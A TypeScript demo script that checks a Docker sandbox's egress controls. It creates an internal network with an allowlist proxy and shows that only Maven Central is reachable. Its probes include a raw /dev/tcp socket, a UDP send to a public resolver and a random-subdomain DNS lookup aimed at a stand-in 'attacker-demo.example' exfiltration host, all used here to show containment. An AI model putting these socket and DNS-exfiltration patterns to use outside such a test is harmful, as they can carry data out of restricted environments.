/**
 * Demo of the egress control of the toolchain containers (RUN-015, CON-110) against the real Docker
 * daemon: `npm run demo:egress` (needs Docker and the internet; builds the egress proxy image on
 * first use and pulls the pinned Maven image if it is missing).
 *
 * It creates a session the way the app does (an `--internal` network for the toolchains plus an
 * allowlist proxy that is their only way out), runs throwaway toolchain containers on it and shows:
 * Maven Central is reachable, any other host is denied and reported as `EGRESS_BLOCKED`, traffic
 * that ignores the proxy (a raw IP, a DNS lookup) has no route, and `egress: NONE` has no route at
 * all. Then it tears the session down and shows nothing was left behind.
 */
import { randomBytes } from 'node:crypto';
import { join } from 'node:path';
import type { EgressBlockedEvent } from '@tpi/contracts';
import {
  createSessionResourceCleaner,
  deriveEgressPolicy,
  workspaceVolumeLabels,
  type EgressPolicy,
  type LogChunk,
} from '@tpi/core';
import { MAVEN_IMAGE, loadExampleStack } from '../src/main/example-stack';
import { createDevIdeImageSource } from '../src/main/adapters/dev-ide-image';
import {
  createDockerEgressGateway,
  egressResourceNames,
} from '../src/main/adapters/docker-egress-gateway';
import { createDockerEngine } from '../src/main/adapters/docker-engine';
import { ideResourceNames } from '../src/main/adapters/docker-ide-provider';
import { createDockerProbe } from '../src/main/adapters/docker-probe';
import { createDockerServiceSupervisor } from '../src/main/adapters/docker-service-supervisor';
import { createDockerToolchainExecutor } from '../src/main/adapters/docker-toolchain-executor';
import { runCommand } from '../src/main/adapters/exec';
import { docker } from './support/docker-cli';

const sessionId = `demo${randomBytes(3).toString('hex')}`;
const noneSessionId = `demn${randomBytes(3).toString('hex')}`;
const names = egressResourceNames(sessionId);
const events: EgressBlockedEvent[] = [];

const line = (text = ''): void => {
  process.stdout.write(`${text}\n`);
};
const title = (text: string): void => {
  line();
  line(`== ${text}`);
};
const indent = (text: string): string =>
  text
    .split('\n')
    .filter((l) => l !== '')
    .map((l) => `  | ${l}`)
    .join('\n');

async function main(): Promise<void> {
  const deps = { platform: process.platform, run: runCommand };
  if (!(await createDockerProbe(deps).ping())) {
    line('No Docker daemon is reachable. Start Docker and run the demo again.');
    process.exitCode = 1;
    return;
  }

  const engine = createDockerEngine(deps);
  const cleaner = createSessionResourceCleaner(engine);
  const stack = loadExampleStack('composed');
  // These probes use Maven-image utilities (curl/bash), not the first toolchain in the payload.
  const toolchain = stack.toolchains.find((candidate) => candidate.alias === 'maven');
  if (toolchain === undefined) throw new Error('the composed stack has no maven toolchain');
  const policy = deriveEgressPolicy(stack.network);
  const none: EgressPolicy = deriveEgressPolicy({ egress: 'NONE', hosts: [] });

  const gateway = createDockerEgressGateway({
    engine,
    image: createDevIdeImageSource({
      run: runCommand,
      contextDir: join('images', 'egress-proxy'),
      tag: 'tpi-egress-proxy:dev',
      label: 'egress proxy',
      buildCommand: 'npm run egress:build',
      buildIfMissing: true,
    }),
    schedule: (callback, delayMs) => {
      const timer = setTimeout(callback, delayMs);
      return () => {
        clearTimeout(timer);
      };
    },
    onEvent: (event) => events.push(event),
    windowMs: 2_000,
  });
  const services = createDockerServiceSupervisor({
    engine,
    image: createDevIdeImageSource({
      run: runCommand,
      contextDir: join('images', 'egress-proxy'),
      tag: 'tpi-egress-proxy:dev',
      label: 'egress proxy',
      buildCommand: 'npm run egress:build',
      buildIfMissing: true,
    }),
    clock: { monotonicMs: () => Date.now() },
    schedule: (callback, delayMs) => {
      const timer = setTimeout(callback, delayMs);
      return () => {
        clearTimeout(timer);
      };
    },
  });
  const executor = createDockerToolchainExecutor({ engine, egress: gateway, services });

  /** One command in a throwaway toolchain container, as `tpi-run maven -- sh -c ...` would run it. */
  const inToolchain = async (
    session: string,
    egress: EgressPolicy,
    script: string,
    shell = 'sh',
  ): Promise<{ runId: string; output: string }> => {
    const runId = `r-${randomBytes(2).toString('hex')}`;
    let output = '';
    const execution = await executor.start(
      {
        sessionId: session,
        runId,
        kind: 'BUILD',
        toolchain,
        command: [shell, '-c', script],
        workdir: '/workspace',
        egress,
        services: stack.services,
        ports: stack.ports,
      },
      (chunk: LogChunk) => {
        output += chunk.text;
      },
    );
    await execution.finished;
    return { runId, output };
  };

  try {
    title('Effective egress policy (platform baseline + stack.network.hosts)');
    line(`  stack.network = ${JSON.stringify(stack.network)}`);
    line(`  policy        = ${JSON.stringify(policy)}`);

    title(`Creating the session "${sessionId}": internal network, outbound network, proxy`);
    for (const id of [sessionId, noneSessionId]) {
      const workspace = ideResourceNames(id).workspace;
      await engine.createVolume({ name: workspace, labels: workspaceVolumeLabels(id) });
    }
    const networking = await gateway.prepare(sessionId, policy);
    line(
      `  toolchain network : ${networking.network}   (docker --internal: no route out, no external DNS)`,
    );
    line(
      `  proxy             : ${networking.proxy?.host ?? '-'}:${String(networking.proxy?.port ?? '')}`,
    );
    const internal = await docker(
      'network',
      'inspect',
      '--format',
      '{{.Internal}}',
      names.internal,
    );
    const outbound = await docker(
      'network',
      'inspect',
      '--format',
      '{{.Internal}}',
      names.outbound,
    );
    line(`  ${names.internal}  Internal=${internal}`);
    line(`  ${names.outbound}  Internal=${outbound}   (only the proxy is attached)`);
    const [proxy] = JSON.parse(await docker('inspect', names.proxy)) as {
      Config: { User: string };
      HostConfig: {
        CapDrop: string[] | null;
        SecurityOpt: string[] | null;
        ReadonlyRootfs: boolean;
        Privileged: boolean;
        PortBindings: Record<string, unknown> | null;
        Memory: number;
      };
      NetworkSettings: { Networks: Record<string, unknown> };
      Mounts: { Destination: string; RW: boolean }[];
    }[];
    if (proxy !== undefined) {
      line(
        `  proxy container   : user=${proxy.Config.User} cap-drop=${(proxy.HostConfig.CapDrop ?? []).join(',')} security-opt=${(proxy.HostConfig.SecurityOpt ?? []).join(',')} read-only rootfs=${String(proxy.HostConfig.ReadonlyRootfs)} privileged=${String(proxy.HostConfig.Privileged)}`,
      );
      line(
        `                      networks=${Object.keys(proxy.NetworkSettings.Networks).join(', ')}   published host ports=${String(Object.keys(proxy.HostConfig.PortBindings ?? {}).length)}`,
      );
      line(
        `                      policy file mounted ${proxy.Mounts.map((m) => `${m.Destination} (${m.RW ? 'rw' : 'read-only'})`).join(', ')}`,
      );
    }

    title('1. Maven Central is reachable through the proxy (the baseline registry)');
    line(
      '  toolchain$ curl -I https://repo.maven.apache.org/maven2/junit/junit/4.13.2/junit-4.13.2.pom',
    );
    const central = await inToolchain(
      sessionId,
      policy,
      'curl -sS -m 30 -I -o /dev/null -w "HTTP %{http_code}\\n" https://repo.maven.apache.org/maven2/junit/junit/4.13.2/junit-4.13.2.pom',
    );
    line(indent(central.output));

    title('2. Any other host is denied, and reported as EGRESS_BLOCKED');
    line(
      '  toolchain$ curl https://example.com   (x3)    curl http://example.org    curl https://api.github.com',
    );
    const denied = await inToolchain(
      sessionId,
      policy,
      [
        'for i in 1 2 3; do curl -sS -m 10 -I -o /dev/null https://example.com 2>&1 | head -1; done',
        'curl -sS -m 10 -I -o /dev/null -w "HTTP %{http_code}\\n" http://example.org/ 2>&1 | tail -1',
        'curl -sS -m 10 -I -o /dev/null https://api.github.com 2>&1 | head -1',
      ].join('; '),
    );
    line(indent(denied.output));
    line(`  (run ${denied.runId}; waiting for the CON-110 window to close...)`);
    const deadline = Date.now() + 20_000;
    while (events.length < 3 && Date.now() < deadline) {
      await new Promise((resolve) => setTimeout(resolve, 200));
    }
    line('  EGRESS_BLOCKED events handed to onRunEvent:');
    for (const event of events) line(`  ${JSON.stringify(event)}`);

    title('3. Traffic that ignores the proxy has no route (raw IP, no-proxy curl)');
    line(
      '  toolchain$ curl --noproxy "*" https://1.1.1.1    bash -c "exec 3<>/dev/tcp/1.1.1.1/443"    cat /proc/net/route',
    );
    const direct = await inToolchain(
      sessionId,
      policy,
      [
        'curl -sS -m 6 --noproxy "*" https://1.1.1.1 -o /dev/null 2>&1 | head -1',
        'timeout 6 bash -c "exec 3<>/dev/tcp/1.1.1.1/443" 2>&1 | head -1',
        'echo "default routes: $(awk \'$2 == "00000000"\' /proc/net/route | wc -l)"',
      ].join('; '),
      'bash',
    );
    line(indent(direct.output));

    title(
      '4. DNS exfiltration has nowhere to go (no external resolver, names resolve only in the proxy)',
    );
    line(
      '  toolchain$ getent hosts leak.attacker-demo.example    getent hosts repo.maven.apache.org    raw UDP to 8.8.8.8:53',
    );
    const dns = await inToolchain(
      sessionId,
      policy,
      [
        'getent hosts "$(head -c 6 /dev/urandom | od -An -tx1 | tr -d " \\n").attacker-demo.example"; echo "exfil lookup exit=$?"',
        'getent hosts repo.maven.apache.org; echo "direct lookup of an ALLOWED host exit=$?  (only the proxy resolves names)"',
        'timeout 6 bash -c "exec 3<>/dev/udp/8.8.8.8/53; echo sent" 2>&1 | head -1',
      ].join('\n'),
      'bash',
    );
    line(indent(dns.output));

    title('5. egress NONE: no proxy at all, not even through one');
    const noneNetworking = await gateway.prepare(noneSessionId, none);
    line(
      `  policy = ${JSON.stringify(none)}   network = ${noneNetworking.network}   proxy = ${noneNetworking.proxy === undefined ? 'none' : 'present'}`,
    );
    const noneRun = await inToolchain(
      noneSessionId,
      none,
      [
        'echo "proxy variables: $(env | grep -ci proxy)"',
        'curl -sS -m 6 https://repo.maven.apache.org -o /dev/null 2>&1 | head -1',
        `curl -sS -m 6 -x http://${names.proxy}:3128 https://repo.maven.apache.org -o /dev/null 2>&1 | head -1`,
      ].join('; '),
    );
    line(indent(noneRun.output));
  } finally {
    title('Tearing the sessions down');
    for (const id of [sessionId, noneSessionId]) {
      await gateway.shutdown(id).catch(() => undefined);
      const report = await cleaner.cleanup(id).catch((error: unknown) => {
        line(`  cleanup failed: ${error instanceof Error ? error.message : String(error)}`);
        return undefined;
      });
      if (report !== undefined) {
        line(`  ${id}: removed containers [${report.removed.containers.join(', ') || '-'}]`);
        line(`  ${' '.repeat(id.length)}  networks [${report.removed.networks.join(', ') || '-'}]`);
        line(`  ${' '.repeat(id.length)}  volumes [${report.removed.volumes.join(', ') || '-'}]`);
      }
      await engine.removeVolume(ideResourceNames(id).workspace).catch(() => undefined);
      const left = [
        await docker('ps', '-a', '--filter', `label=tpi.session=${id}`, '-q'),
        await docker('network', 'ls', '--filter', `label=tpi.session=${id}`, '-q'),
        await docker('volume', 'ls', '--filter', `label=tpi.session=${id}`, '-q'),
      ].join('');
      line(`  resources still carrying the label of ${id}: ${left === '' ? 'none' : left}`);
    }
    line();
    line(
      `(toolchain image ${MAVEN_IMAGE.slice(0, 22)}..., ${String(events.length)} EGRESS_BLOCKED events)`,
    );
  }
}

main().catch((error: unknown) => {
  process.stderr.write(`${error instanceof Error ? error.message : String(error)}\n`);
  process.exitCode = 1;
});
